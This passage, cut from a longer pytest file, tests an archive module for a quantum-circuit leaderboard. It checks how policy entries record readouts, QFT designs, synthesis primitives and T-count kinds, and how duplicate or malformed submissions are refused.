    published contract, whose primitive block is a union DISCRIMINATED on `tKind` with that same vocabulary.

    An earlier draft recorded the axis as `tSiteKind`. Fails if `write_policy` writes it under that name
    again, or under any key other than `tKind`."""
    checkout = plain(tmp_path)
    put(checkout, primitive=primitive)
    entry = entry_of(checkout, HEAD)
    assert entry["tKind"] == kind, "the per-site axis is recorded as tKind"
    assert "tSiteKind" not in entry, "the earlier name for the per-site axis is gone from the archive"
    assert "tClaimKind" not in entry, "an entry records the per-site T kind as tKind and under no other key"
    # And the refusal moved with the key: an entry naming the axis the old way is a contradicted T kind, not
    # an accepted one, so a half-applied rename cannot pass check_entry.
    with pytest.raises(ap.ArchiveRefused, match="never the same claim"):
        ap.check_entry({"policy_id": HEAD, "primitive": primitive, "tSiteKind": kind})


@pytest.mark.parametrize("first,second", [(None, B2), (B2, None), (B2, B3), (B3, B2)])
def test_your_own_policy_with_another_primitive_is_a_standalone_only_variant(first, second, tmp_path):
    # Fails if plan_readout_variant compares on the readout alone (`chosen == readout`) instead of on the whole
    # result kind: a different synthesis primitive would then be refused as a repeat of the policy it re-prices.
    # Both arrival orders, including arriving before and after the plain default entry.
    checkout = plain(tmp_path)
    assert put(checkout, primitive=first) is True
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
               primitive=second) is True
    earlier, variant = entry_of(checkout, HEAD), entry_of(checkout, HEAD2)
    assert variant.get("primitive") == second and variant["boards"] == ["pp"], \
        "a primitive re-prices the standalone board only -- the full order-finding board takes no primitive"
    assert variant["readout"] == "coherent", "the readout axis is untouched by a primitive variant"
    if first is None:
        assert "primitive" not in earlier and "boards" not in earlier, "the legacy default entry is never backfilled"
    else:
        assert earlier["primitive"] == first and earlier["boards"] == ["pp", "full"]


def test_a_readout_variant_and_a_primitive_variant_divide_the_boards_the_other_way(tmp_path):
    # Fails if variant_boards stops reading AXIS_BOARD and hard-codes one half: the readout re-prices the full run and
    # surrenders the standalone row to the earlier entry, a primitive does exactly the reverse.
    for name, axis, boards in (("readout", {"readout": "semiclassical"}, ["full"]), ("primitive", {"primitive": B2}, ["pp"])):
        checkout = plain(tmp_path, name)
        put(checkout)
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, **axis,
            **({"pp_entry": HEAD} if name == "readout" else {}))
        assert entry_of(checkout, HEAD2)["boards"] == boards, name


def test_a_primitive_that_also_changes_the_full_run_claims_the_full_board_and_is_refused_next_to_a_same_readout_row(tmp_path):
    # Fails if the boards are read off one axis rather than the union: an entry that re-prices BOTH rows claims the full board
    # as well, and the publisher keeps one design per readout there, so it is a repeat of the earlier same-readout entry.
    checkout = plain(tmp_path)
    put(checkout)
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="full-board readout rule"):
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
            primitive=B2, design=BANDED)
    assert (checkout / ap.INDEX_PATH).read_bytes() == before


@pytest.mark.parametrize("primitive", [None, B2, B3])
def test_the_same_policy_with_the_same_primitive_is_still_a_repeat(primitive, tmp_path):
    # Fails if the generalised comparison stops raising DuplicatePolicy when every axis agrees -- the repeat
    # DUPLICATE_RULES have always refused.
    checkout = plain(tmp_path)
    put(checkout, primitive=primitive)
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="already submitted") as refused:
        put(checkout, verification(SOURCE2), head=HEAD2, source=SOURCE2, primitive=primitive)
    assert refused.value.duplicate_of["policyId"] == HEAD and refused.value.source == "the readout variant planner"
    assert (checkout / ap.INDEX_PATH).read_bytes() == before, "the refused repeat wrote nothing"
    assert not (checkout / ap.DIR / HEAD2).exists()


def test_a_phase_triple_product_primitive_occupies_its_own_board_and_never_the_full_run(tmp_path):
    # Fails if BOARDS_OF is dropped and every policy is read as the PhaseProduct pair: a PhaseTripleProduct policy does
    # not enter the full order-finding board at all, so its primitive entry names ["ptp"] and claims no full-run row.
    checkout = plain(tmp_path)
    assert put(checkout, ptp()) is True
    assert put(checkout, ptp(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, primitive=B3) is True
    assert entry_of(checkout, HEAD2)["boards"] == ["ptp"] and entry_of(checkout, HEAD2)["primitive"] == B3
    assert "boards" not in entry_of(checkout, HEAD), "the legacy PhaseTripleProduct entry is read, not rewritten"


def test_an_unknown_primitive_or_design_is_refused_and_writes_nothing(tmp_path):
    # Fails if write_policy accepts a primitive name or a design body without asking the planner, which is the only
    # check of either (the same arrangement as for the readout).
    checkout = plain(tmp_path)
    for kw, why in ((dict(primitive="catalytic-b2"), "unknown synthesis primitive"),      # the selector label, not the attested name
                    (dict(primitive="rossSelinger"), "unknown synthesis primitive"),      # the default is no key, never a value
                    (dict(design={}), "unknown QFT design"),
                    (dict(design={"data": "approximate"}), "unknown QFT design"),
                    (dict(design=["data"]), "unknown QFT design")):
        with pytest.raises(ap.ArchiveRefused, match=why):
            put(checkout, **kw)
    assert ap.read_index(checkout)["policies"] == [] and not (checkout / ap.DIR).exists()


def test_a_primitive_on_the_full_order_finding_board_is_refused(tmp_path):
    # Fails if the planner stops checking the board a result kind is archived for. `primitive_overlay` refuses the full
    # board by name ("a standalone primitive is priced on the PhaseProduct and PhaseTripleProduct boards only"); an
    # archive row claiming a full-run primitive would outlive that refusal.
    checkout = plain(tmp_path)
    v = verification()
    v["board"] = "full"
    with pytest.raises(ap.ArchiveRefused, match="cannot be archived for the 'full' board"):
        put(checkout, v, primitive=B2)
    assert ap.read_index(checkout)["policies"] == [] and not (checkout / ap.DIR).exists()


def test_the_same_head_priced_as_a_different_result_is_refused_not_a_no_op(remote):
    # Fails if the idempotency check still compares only the source, the digest and the summary: a readout, a primitive
    # and a design all leave those three identical, so re-running one head with a different result silently returned
    # "already archived" and kept the first entry.
    bare, clone = remote
    first = archive(clone, primitive=B2)
    assert archive(clone, primitive=B2)["added"] is False, "the exact retry is still a no-op"
    before = tip(bare)
    for kw in (dict(primitive=B3), dict(primitive=None), dict(primitive=B2, design=CATALYTIC),
               dict(primitive=B2, readout="semiclassical")):
        with pytest.raises(ap.ArchiveRefused, match="already archived as a different result"):
            archive(clone, **kw)
    assert tip(bare) == before == first["commit"], "nothing was pushed, and the first entry still stands"
    assert entry_of(clone, HEAD)["primitive"] == B2


def test_another_participants_primitive_is_its_own_result_and_only_identified(remote):
    # Fails if the generalised variant rule reaches other participants: DUPLICATE_RULES must keep deciding for them,
    # and their primitive-bearing submission is its own primitive, never a variant of a policy they do not own.
    bare, clone = remote
    archive(clone)
    got = archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
                  login="other", primitive=B3)
    assert got["added"] is True
    assert [(d["policyId"], d["sameParticipant"]) for d in got["duplicates"]] == [(HEAD, False)]
    entry = entry_of(clone, HEAD2)
    assert entry["boards"] == ["pp", "full"] and entry["primitive"] == B3 and entry["tKind"] == "expectedAdaptive"


def test_an_entry_may_never_carry_a_bare_price_or_a_contradicted_T_kind():
    # Fails if check_entry is dropped or stops being called from write_policy. This is the archive's own refusal to be
    # the place the distinction is lost: a bare number a reader could rank without its kind, or a primitive recorded
    # with the other primitive's kind of T.
    for bare in ap.BARE_PRICE_KEYS:
        with pytest.raises(ap.ArchiveRefused, match="never the number"):
            ap.check_entry({"policy_id": HEAD, "primitive": B3, "tKind": "expectedAdaptive", bare: 143366613})
    for primitive, wrong in ((B3, "deterministic"), (B2, "expectedAdaptive"), (B2, None)):
        with pytest.raises(ap.ArchiveRefused, match="never the same claim"):
            ap.check_entry({"policy_id": HEAD, "primitive": primitive, "tKind": wrong})
    assert ap.check_entry({"policy_id": HEAD})["policy_id"] == HEAD, "a legacy entry passes unchanged"


# ---- the QFT design: the archive is the only place that can say WHICH design produced a row

def test_a_design_bearing_entry_names_the_design_because_nothing_else_records_it(tmp_path):
    # Fails if write_policy drops the `design` key. `mapping.row_of` copies no design key and the published row's
    # field set is closed with no field for one -- an unrecognised key is rejected, not ignored
    # (`SITE_ROW_FIELDS` in export_v2/pytests/test_design_price_plumbing.py) -- while `mapping.ranked_price_of` now
    # ranks the projection's own T and qubits, so without this key a design-bearing result is recorded nowhere at all.
    checkout = plain(tmp_path)
    put(checkout)
    # Another participant: this one's own coherent row already holds the coherent design slot (the full-board readout rule).
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, login="other",
               design={"work": CATALYTIC["data"], "data": BANDED["data"]}, pp_entry=HEAD) is True
    entry = entry_of(checkout, HEAD2)
    assert list(entry["design"]) == ["data", "work"], "the families are recorded in a stable order"
    assert entry["design"]["data"] == BANDED["data"] and entry["boards"] == ["full"]
    assert "primitive" not in entry and entry["readout"] == "coherent"


@pytest.mark.parametrize("first,second", [(None, BANDED), (BANDED, None), (BANDED, CATALYTIC)])
def test_your_own_policy_with_another_qft_design_is_refused_next_to_a_same_readout_full_board_row(first, second, tmp_path):
    # A QFT design re-prices the full run, at mapping.DESIGN_DELTA, and nothing else; the publisher keeps one design per
    # readout on that board, so a second same-readout design is a repeat (the design is still part of the planner's comparison:
    # only the refusal's name tells the two repeats apart).
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, design=first) is True
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="full-board readout rule"):
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, design=second)
    assert (checkout / ap.INDEX_PATH).read_bytes() == before


AQFT_47 = {"schema": ap.AQFT_SCHEMA, "dataCarry": {"choice": "arithmeticCT", "t": 47}, "scratch": {"choice": "arithmeticCT", "t": 47}, "work": {"choice": "arithmeticCT", "t": 47}}
AQFT_46 = {"schema": ap.AQFT_SCHEMA, "dataCarry": {"choice": "arithmeticCT", "t": 46}, "scratch": {"choice": "arithmeticCT", "t": 45}, "work": {"choice": "arithmeticCT", "t": 46}}


@pytest.mark.parametrize("readout", ["coherent", "semiclassical"])
def test_a_same_readout_variant_of_your_own_published_full_board_row_is_refused_early(readout, tmp_path):
    # Fails if the planner admits a full-board variant that the publisher can only refuse (PRs 195 and 213: the same policy with
    # a different AQFT driver archived as a full-only variant, then "HTTP 400: This participant already has the <readout> design
    # for this policy"). The publisher keeps one coherent and one measured design per participant per policy on the full board.
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, readout=readout, aqft=AQFT_47) is True
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="already submitted") as refused:
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, readout=readout, aqft=AQFT_46)
    assert refused.value.duplicate_of["policyId"] == HEAD and refused.value.duplicate_of["sameParticipant"] is True
    assert "full-board readout rule" in str(refused.value), "the refusal names which check found it"
    assert (checkout / ap.INDEX_PATH).read_bytes() == before, "the refused variant wrote nothing"


def test_another_readout_with_another_aqft_driver_is_still_a_full_only_variant(tmp_path):
    # The rule is per readout: the other readout's design is the one extra full-board entry the publisher allows.
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, readout="semiclassical", aqft=AQFT_47) is True
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
               readout="coherent", aqft=AQFT_46, pp_entry=HEAD) is True
    assert entry_of(checkout, HEAD2)["boards"] == ["full"]


def test_a_same_readout_primitive_variant_that_claims_only_the_standalone_board_is_still_allowed(tmp_path):
    # The publisher's check does not run for a submission that claims no full board, so this variant publishes.
    checkout = plain(tmp_path)
    assert put(checkout) is True
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, primitive="catalyticB2") is True
    assert entry_of(checkout, HEAD2)["boards"] == ["pp"]


def test_another_participants_same_readout_variant_is_not_refused_by_this_rule(tmp_path):
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, readout="semiclassical", aqft=AQFT_47) is True
    assert put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, login="someone-else",
               readout="semiclassical", aqft=AQFT_46, pp_entry=HEAD) is True


def test_the_same_policy_with_the_same_design_is_still_a_repeat(tmp_path):
    # Fails if the design comparison is by identity or by presence rather than by value.
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, design=BANDED)
    before = (checkout / ap.INDEX_PATH).read_bytes()
    with pytest.raises(ap.DuplicatePolicy, match="already submitted"):
        put(checkout, verification(SOURCE2), head=HEAD2, source=SOURCE2, design=dict(BANDED))
    assert (checkout / ap.INDEX_PATH).read_bytes() == before, "the refused repeat wrote nothing"


def test_a_result_that_reprices_no_board_of_this_policy_is_refused(tmp_path):
    # Fails if the empty-boards guard is dropped: a readout or a design re-prices the full order-finding run, which a
    # PhaseTripleProduct policy does not enter, so such an entry would be written claiming its own board, or `boards:
    # []` -- a row claiming no board at all. Refused with and without an earlier entry to be a variant of.
    for kw in (dict(design=BANDED), dict(readout="semiclassical")):
        checkout = plain(tmp_path, f"ptp-{len(kw)}{list(kw)[0]}")
        with pytest.raises(ap.ArchiveRefused, match="re-prices no board of a 'ptp' policy"):
            put(checkout, ptp(), **kw)
        assert ap.read_index(checkout)["policies"] == [] and not (checkout / ap.DIR).exists()
        put(checkout, ptp())
        with pytest.raises(ap.ArchiveRefused, match="re-prices no board of a 'ptp' policy"):
            put(checkout, ptp(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, **kw)
        assert [p["policy_id"] for p in ap.read_index(checkout)["policies"]] == [HEAD]


# --- two archive checks must not raise byte-identical messages ---------------------------------
# Nothing below changes which submissions are archived or refused; only the reason says which check refused.

def test_a_summary_rule_says_which_copy_of_the_file_it_read(remote):
    # Production change that would fail this: dropping either parenthetical from the two
    # summary_tex.problem call sites (github_summary and check_summary). The same three messages
    # ("empty", the size limit, the UTF-8/control-character rules) are raised once for GitHub's copy
    # at the head commit and once when the verification is cross-checked against it. An operator
    # cannot otherwise tell a bad file in the pull request from a verification that carries a
    # different one.
    _, clone = remote
    bad = "  \n"
    with pytest.raises(ap.ArchiveRefused) as cross_check:
        archive(clone, with_summary(bad), summary=bad)
    fetched = {"type": "file", "encoding": "base64", "content": base64.encodebytes(bad.encode()).decode()}
    with pytest.raises(ap.ArchiveRefused) as at_head:
        ap.github_summary(HEAD, "tok", lambda url, token, payload=None: fetched)
    for refused in (cross_check, at_head):
        assert "empty" in str(refused.value), str(refused.value)          # the anchor: summary_tex's own message
    assert str(cross_check.value) != str(at_head.value)
    assert "head commit" in str(at_head.value) and "cross-checking" in str(cross_check.value)


def test_the_duplicate_refusal_says_which_check_found_the_repeat(remote):
    # Production change that would fail this: dropping DuplicatePolicy's `source` argument, or
    # passing the same label from both sites. The readout variant planner and the writer's own
    # duplicate rules raised a byte-identical message, and the planner's refusal is sometimes caught
    # as control flow, so an operator could not tell where the repeat was found.
    _, clone = remote
    archive(clone)
    # The writer's own rule, reached only when a repeat by ANOTHER participant is set to refuse: the same participant's
    # repeat is found earlier, by the planner, which is exactly the distinction this patch makes visible.
    with pytest.raises(ap.DuplicatePolicy) as writer:
        with pytest.MonkeyPatch.context() as patch:
            patch.setitem(ap.DUPLICATE_RULES, "other_participant", "refuse")
            archive(clone, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
                    login="other")
    with pytest.raises(ap.DuplicatePolicy) as planner:
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2)
    for refused in (writer, planner):
        assert "already submitted this exact policy" in str(refused.value), str(refused.value)   # the anchor
    assert str(writer.value) != str(planner.value)
    assert planner.value.source == "the readout variant planner", "the same participant's repeat is found by the planner"
    assert "writing the entry" in writer.value.source
    # The source must be IN the message, not only on the exception: the CLI reports str(e) as the reason
    # (intake_v2.py's duplicate arm), so an operator reading a refused run sees only the text.
    for refused in (writer, planner):
        assert refused.value.source in str(refused.value), str(refused.value)
    # Two repeats that differ only in which check found them must not read the same, which is the collision itself.
    same = {"policyId": HEAD, "login": "tester", "pull": 7, "createdAt": "2026-11-08T10:00:00Z", "sameParticipant": True}
    assert str(ap.DuplicatePolicy(same, "the readout variant planner")) != str(ap.DuplicatePolicy(same))


def test_the_duplicate_rules_still_refuse_and_accept_exactly_what_they_did(remote):
    # Production change that would fail this: letting the `source` argument change the duplicate
    # decision rather than only the reason. The same participant repeating a policy is still
    # refused, another participant is still archived with the repeat recorded, and
    # plan_readout_variant still returns (rather than raises) for the other readout.
    bare, clone = remote
    archive(clone)
    before = tip(bare)
    with pytest.raises(ap.DuplicatePolicy):
        archive(clone, verification(SOURCE2), head=HEAD2, source=SOURCE2)
    assert tip(bare) == before, "nothing was pushed"
    index = archived_entry({"policies": []})
    assert ap.plan_readout_variant(index, digest="d" * 16, login="tester", head_sha=HEAD, mode="pair",
                                   readout="semiclassical", published_ids={"ef" * 20}) == "ef" * 20


# ---- the synthesis methods: the duplicate key carries the RESOLVED per-site methods

def resolved(**sites):
    out = {s: "ross_selinger" for s in ap.SYNTHESIS_SITES["reference"]}
    out.update(sites)
    return out


FALLBACK_ALL = {s: "fallback" for s in ap.SYNTHESIS_SITES["reference"]}
HEAD3 = "ef" * 20
SOURCE3 = "namespace PolicySubmission\n-- the same policy, third copy\n"


def test_the_archive_synthesis_sites_and_methods_are_the_overlays():
    # Fails if the two lists drift: the archive would refuse (or admit) a resolution the overlay does not price.
    from export_v2 import fallback_overlay
    assert ap.SYNTHESIS_METHODS == fallback_overlay.METHODS
    assert fallback_overlay.duplicate_key({"global": "fallback"}) == FALLBACK_ALL
    assert set(fallback_overlay.duplicate_key({"comparator": "direct"}, hybrid=True)) == set(ap.SYNTHESIS_SITES["hybrid"])


def test_a_synthesis_entry_records_its_resolution_and_an_expected_t_kind(tmp_path):
    # Fails if write_policy drops the axis, so an expected T would be archived as the default result.
    checkout = plain(tmp_path)
    with pre_rule():
        assert put(checkout, synthesis=FALLBACK_ALL) is True
    entry = entry_of(checkout, HEAD)
    assert entry["synthesis"] == FALLBACK_ALL and entry["tKind"] == "expected" and entry["boards"] == ["pp", "full"]
    with pytest.raises(ap.ArchiveRefused, match="expected T"):
        ap.check_entry({"policy_id": HEAD, "synthesis": FALLBACK_ALL, "tKind": "deterministic"})


# freeing:audit-fix B3 -- catalyticB2 beside a synthesis method: one mixed T kind, its own key, no existing entry moves
def test_catalytic_b2_beside_a_synthesis_method_is_archived_with_the_mixed_t_kind_and_nothing_else_moves(tmp_path):
    """Fails if the pair is refused, is recorded as a deterministic or an expected T alone, or if the primitive-only and the synthesis-only
    entries stop recording the kinds they have always recorded (an entry already archived keeps its key)."""
    checkout = plain(tmp_path)
    with pre_rule():       # the key mechanics of the pair; the entry rule refuses a design beside catalyticB2 (R:pp-input-full-primitive)
        assert put(checkout, primitive=B2, full_primitive=B2, synthesis=FALLBACK_ALL) is True
    pair = entry_of(checkout, HEAD)
    assert pair["primitive"] == B2 and pair["fullPrimitive"] == B2 and pair["synthesis"] == FALLBACK_ALL
    assert pair["tKind"] == ap.MIXED_T_KIND == "deterministicPlusExpected" and pair["fullPrimitiveTKind"] == "deterministic"
    assert ap.MIXED_T_KIND not in (*ap.PRIMITIVE_T_SITE_KIND.values(), "expected"), "the mixed kind is distinct from every kind already archived"
    assert not [k for k in ap.BARE_PRICE_KEYS if k in pair]
    alone = plain(tmp_path, "alone")
    put(alone, primitive=B2, full_primitive=B2)
    assert entry_of(alone, HEAD)["tKind"] == "deterministic"
    only = plain(tmp_path, "only")
    with pre_rule():
        put(only, synthesis=FALLBACK_ALL)
    assert entry_of(only, HEAD)["tKind"] == "expected"


def test_the_mixed_t_kind_is_for_the_b2_pair_alone_and_the_b3_pair_is_an_expectation():
    pair = {"policy_id": HEAD, "primitive": B2, "synthesis": FALLBACK_ALL}
    assert ap.check_entry({**pair, "tKind": ap.MIXED_T_KIND})["tKind"] == ap.MIXED_T_KIND
    for kind in ("deterministic", "expected", "expectedAdaptive", None):
        with pytest.raises(ap.ArchiveRefused, match="deterministicPlusExpected"):
            ap.check_entry({**pair, **({"tKind": kind} if kind else {})})
    # adaptiveB3's expected base plus the method's expectation is an expectation, and records that kind only
    assert ap.check_entry({**pair, "primitive": B3, "tKind": "expected"})["tKind"] == "expected"
    for kind in (ap.MIXED_T_KIND, "expectedAdaptive", "deterministic"):
        with pytest.raises(ap.ArchiveRefused, match="beside adaptiveB3 an 'expected' one"):
            ap.check_entry({**pair, "primitive": B3, "tKind": kind})
    for alone in ({"policy_id": HEAD, "primitive": B2}, {"policy_id": HEAD, "synthesis": FALLBACK_ALL}, {"policy_id": HEAD}):
        with pytest.raises(ap.ArchiveRefused):
            ap.check_entry({**alone, "tKind": ap.MIXED_T_KIND})


def test_the_pair_is_a_repeat_like_any_other_same_readout_result(tmp_path):
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, primitive=B2, full_primitive=B2, synthesis=FALLBACK_ALL)
        with pytest.raises(ap.DuplicatePolicy):
            put(checkout, verification(SOURCE2), head=HEAD2, source=SOURCE2, primitive=B2, full_primitive=B2, synthesis=dict(FALLBACK_ALL))


def test_another_synthesis_resolution_is_a_same_readout_full_board_repeat_like_the_same_one(tmp_path):
    # A synthesis resolution re-prices the full run, so a different resolution next to a same-readout full-board row is
    # refused by the full-board readout rule, and the same resolution by the planner's own comparison.
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, synthesis=FALLBACK_ALL)
    with pytest.raises(ap.DuplicatePolicy, match="full-board readout rule"):
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
            synthesis=resolved(step2="direct"))
    with pytest.raises(ap.DuplicatePolicy, match="already submitted"):
        put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3,
            synthesis=dict(FALLBACK_ALL))


def test_a_malformed_or_all_default_synthesis_resolution_is_refused(tmp_path):
    # Fails if an all-Ross-Selinger map (the default, recorded as no key) or an unknown method is archived.
    for i, bad in enumerate((resolved(), {**FALLBACK_ALL, "step3": "fallback"}, {**FALLBACK_ALL, "step1": "adaptive_b3"})):
        with pytest.raises(ap.ArchiveRefused, match="unknown synthesis design"):
            put(plain(tmp_path, f"bad{i}"), synthesis=bad)


# ---- new order-finding submissions take a PhaseProduct-board entry as their input (`phaseProductEntry`, R:pp-input-*)

SEMI = dict(readout="semiclassical")


def of_put(checkout, **kw):
    """An order-finding design (the semiclassical readout) of the policy at HEAD, by another participant, as HEAD2."""
    kw.setdefault("login", "other")
    return put(checkout, kw.pop("v", None) or verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2,
               **{**SEMI, **kw})


def test_the_order_finding_axes_are_the_axes_that_reprice_the_full_board_alone():
    # Fails if a PhaseProduct-row axis (leaf, full-board primitive, adder, standalone primitive) is read as an
    # order-finding design, or a full-only axis is missed: the rule would then refuse PhaseProduct submissions or let
    # order-finding designs in without an input.
    assert ap.order_finding_axes(dict(ap.KIND_DEFAULT)) == []
    assert ap.order_finding_axes({**ap.KIND_DEFAULT, "readout": "coherent"}) == []
    for axis, value in (("leaf", {"schema": ap.LEAF_SCHEMA, "form": "cma"}), ("fullPrimitive", B2), ("adder", "sliced"), ("primitive", B3)):
        assert ap.order_finding_axes({**ap.KIND_DEFAULT, axis: value}) == [], axis
    for axis, value in (("readout", "semiclassical"), ("design", BANDED), ("comparator", {"comparator": ap.HYBRID_COMPARATOR}),
                        ("synthesis", FALLBACK_ALL), ("aqft", AQFT_47)):
        assert ap.order_finding_axes({**ap.KIND_DEFAULT, axis: value}) == [axis], axis
    assert sorted(a for a in ap.KIND_DEFAULT if ap.AXIS_BOARD[a] == "full") == ["aqft", "comparator", "design", "readout", "synthesis"]


def test_an_order_finding_design_without_a_phase_product_entry_is_refused_and_writes_nothing(tmp_path):
    for kw in (SEMI, dict(design=BANDED), dict(synthesis=FALLBACK_ALL), dict(readout="semiclassical", aqft=AQFT_47)):
        checkout = plain(tmp_path, f"missing-{'-'.join(kw)}")
        with pytest.raises(ap.PPInputRefused, match="R:pp-input-missing"):
            put(checkout, **kw)
        assert ap.read_index(checkout)["policies"] == [] and not (checkout / ap.DIR).exists()


def test_a_phase_product_submission_needs_no_entry_and_may_not_name_one(tmp_path):
    checkout = plain(tmp_path)
    assert put(checkout) is True
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-unused"):
        put(checkout, verification(SOURCE2, created="2026-11-09T10:00:00Z"), head=HEAD2, source=SOURCE2, login="other", pp_entry=HEAD)
    for kw in (dict(leaf={"schema": ap.LEAF_SCHEMA, "form": "cma", "max_error": "1e-4"}), dict(adder="sliced"), dict(full_primitive=B2)):
        assert put(plain(tmp_path, f"pp-{'-'.join(kw)}"), **kw) is True, kw


def test_another_participants_phase_product_entry_is_taken_as_the_input(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    planned = {}
    assert of_put(checkout, pp_entry=HEAD, variant=planned) is True
    assert planned == {"boards": ["full"], "primitiveFrom": HEAD}
    entry = entry_of(checkout, HEAD2)
    assert entry["boards"] == ["full"] and entry[ap.PP_ENTRY_KEY] == HEAD and entry["readout"] == "semiclassical"
    again = {}
    assert of_put(checkout, pp_entry=HEAD, variant=again) is False and again == planned, "a retried publication prices the same boards"
    assert "boards" not in entry_of(checkout, HEAD) and ap.PP_ENTRY_KEY not in entry_of(checkout, HEAD), "the input entry is never rewritten"


def test_the_named_entry_must_be_a_published_unretired_phase_product_entry(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-unknown"):
        of_put(checkout, pp_entry="9" * 40)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-unknown"):
        of_put(checkout, pp_entry=HEAD, published_ids={"c" * 40})            # archived, never published
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-retired"):
        of_put(checkout, pp_entry=HEAD, published_ids={HEAD}, retired_ids={HEAD})
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-form"):
        of_put(checkout, pp_entry=HEAD.upper())
    assert of_put(checkout, pp_entry=HEAD, published_ids={HEAD}, retired_ids=set()) is True


def test_the_named_entry_must_hold_a_phase_product_row_of_the_same_policy(tmp_path):
    # A PhaseTripleProduct entry, an order-finding variant (no PhaseProduct row), and another policy are refused.
    checkout = plain(tmp_path, "ptp")
    put(checkout, ptp())
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-board"):
        of_put(checkout, pp_entry=HEAD)
    checkout = plain(tmp_path, "variant")
    put(checkout)
    of_put(checkout, pp_entry=HEAD)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-board"):
        put(checkout, verification(SOURCE3, created="2026-11-10T10:00:00Z"), head=HEAD3, source=SOURCE3, login="third",
            readout="semiclassical", aqft=AQFT_47, pp_entry=HEAD2)
    checkout = plain(tmp_path, "other-policy")
    put(checkout)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-policy"):
        of_put(checkout, v=verification(SOURCE2, digest="e" * 16, created="2026-11-09T10:00:00Z"), pp_entry=HEAD)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-policy"):
        of_put(checkout, pp_entry=HEAD, route="tree")


def test_the_named_entry_must_be_priced_alike_on_the_phase_product_row(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-kind"):
        of_put(checkout, pp_entry=HEAD, adder="sliced")
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-kind"):
        of_put(checkout, pp_entry=HEAD, leaf={"schema": ap.LEAF_SCHEMA, "form": "cma", "max_error": "1e-4"})
    with pytest.raises(ap.PPInputRefused, match=r"\['primitive'\].*R:pp-input-kind"):
        of_put(checkout, pp_entry=HEAD, primitive=B3)
    with pytest.raises(ap.PPInputRefused, match=r"\['fullPrimitive'\].*R:pp-input-kind"):     # freeing:b2-lift: a design beside catalyticB2 on a plain entry
        of_put(checkout, pp_entry=HEAD, full_primitive=B2)
    leafy = plain(tmp_path, "leaf")
    put(leafy, leaf={"schema": ap.LEAF_SCHEMA, "form": "cma", "max_error": "250e-6"})
    assert of_put(leafy, pp_entry=HEAD, leaf={"schema": ap.LEAF_SCHEMA, "form": "cma", "max_error": "25e-5"}) is True, \
        "one leaf declaration, however its ceiling is written"
    assert entry_of(leafy, HEAD2)["boards"] == ["full"]


def test_an_order_finding_design_the_entry_already_holds_is_a_repeat(tmp_path):
    checkout = plain(tmp_path)
    with pre_rule():
        put(checkout, readout="semiclassical", aqft=AQFT_47)              # a pre-rule design entry, on both boards
    with pytest.raises(ap.PPInputRefused, match="R:pp-input-repeat"):
        of_put(checkout, pp_entry=HEAD, aqft=dict(AQFT_47))
    assert of_put(checkout, pp_entry=HEAD, aqft=AQFT_46) is True, "another design on it is its own result"


def test_what_the_verification_reused_must_be_the_entrys_archived_evidence(tmp_path):
    checkout = plain(tmp_path)
    put(checkout)
    v = verification(SOURCE2, created="2026-11-09T10:00:00Z")
    v["ppEntry"] = {"id": HEAD, "reused": ["mirror"]}
    assert of_put(checkout, v=dict(v), pp_entry=HEAD) is True, "the archived verification's envelope is the one it reused"
    other = plain(tmp_path, "forged")
    put(other)
    for bad, why in (({**v, "envelope": {"record": {"verdict": "accepted", "x": 1}}}, "is not the one archived"),
                     ({**v, "ppEntry": {"id": "9" * 40, "reused": ["mirror"]}}, "another PhaseProduct entry"),
